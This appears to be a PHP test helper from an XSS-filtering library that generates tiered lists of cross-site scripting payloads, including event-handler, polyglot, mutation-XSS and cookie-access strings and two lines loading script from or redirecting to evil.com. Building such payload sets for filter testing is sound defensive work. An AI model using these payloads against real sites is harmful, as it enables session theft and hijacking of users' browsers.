<?php

namespace KD\XssShield\Testing;

class PayloadGenerator
{
    /**
     * Generate XSS attack payloads.
     */
    public function generate(string $type = 'basic'): array
    {
        $payloads = [];

        if (in_array($type, ['basic', 'all'])) {
            $payloads = array_merge($payloads, $this->getBasicPayloads());
        }

        if (in_array($type, ['moderate', 'all'])) {
            $payloads = array_merge($payloads, $this->getModeratePayloads());
        }

        if (in_array($type, ['comprehensive', 'all'])) {
            $payloads = array_merge($payloads, $this->getComprehensivePayloads());
        }

        return $payloads;
    }

    /**
     * Get basic XSS payloads.
     */
    protected function getBasicPayloads(): array
    {
        return [
            [
                'type' => 'script_injection',
                'description' => 'Basic script tag',
                'payload' => '<script>alert("XSS")</script>',
            ],
            [
                'type' => 'script_injection',
                'description' => 'Script with src attribute',
                'payload' => '<script src="http://evil.com/xss.js"></script>',
            ],
            [
                'type' => 'event_handler',
                'description' => 'Onclick event',
                'payload' => '<img src=x onerror="alert(\'XSS\')">',
            ],
            [
                'type' => 'event_handler',
                'description' => 'Onload event',
                'payload' => '<body onload="alert(\'XSS\')">',
            ],
            [
                'type' => 'protocol_handler',
                'description' => 'JavaScript protocol',
                'payload' => '<a href="javascript:alert(\'XSS\')">Click</a>',
            ],
        ];
    }

    /**
     * Get moderate XSS payloads.
     */
    protected function getModeratePayloads(): array
    {
        return [
            [
                'type' => 'encoded_attack',
                'description' => 'HTML entity encoded',
                'payload' => '&lt;script&gt;alert("XSS")&lt;/script&gt;',
            ],
            [
                'type' => 'encoded_attack',
                'description' => 'URL encoded',
                'payload' => '%3Cscript%3Ealert(%22XSS%22)%3C/script%3E',
            ],
            [
                'type' => 'dom_xss',
                'description' => 'Document.cookie access',
                'payload' => '<img src=x onerror="document.cookie">',
            ],
            [
                'type' => 'svg_xss',
                'description' => 'SVG with script',
                'payload' => '<svg onload="alert(\'XSS\')">',
            ],
            [
                'type' => 'css_injection',
                'description' => 'CSS expression',
                'payload' => '<div style="background:url(javascript:alert(\'XSS\'))">',
            ],
        ];
    }

    /**
     * Get comprehensive XSS payloads.
     */
    protected function getComprehensivePayloads(): array
    {
        return [
            [
                'type' => 'polyglot',
                'description' => 'Polyglot payload',
                'payload' => 'javascript:/*--></title></style></textarea></script></xmp><svg/onload=\'+/"/+/onmouseover=1/+/[*/[]/+alert(1)//\'>',
            ],
            [
                'type' => 'mutation_xss',
                'description' => 'Mutation XSS',
                'payload' => '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
            ],
            [
                'type' => 'protocol_handler',
                'description' => 'Data URI',
                'payload' => '<a href="data:text/html,<script>alert(\'XSS\')</script>">Click</a>',
            ],
            [
                'type' => 'event_handler',
                'description' => 'Multiple event handlers',
                'payload' => '<img src=x onerror="alert(1)" onload="alert(2)">',
            ],
            [
                'type' => 'dom_xss',
                'description' => 'Window.location manipulation',
                'payload' => '<img src=x onerror="window.location=\'http://evil.com\'">',
            ],
        ];
    }
}
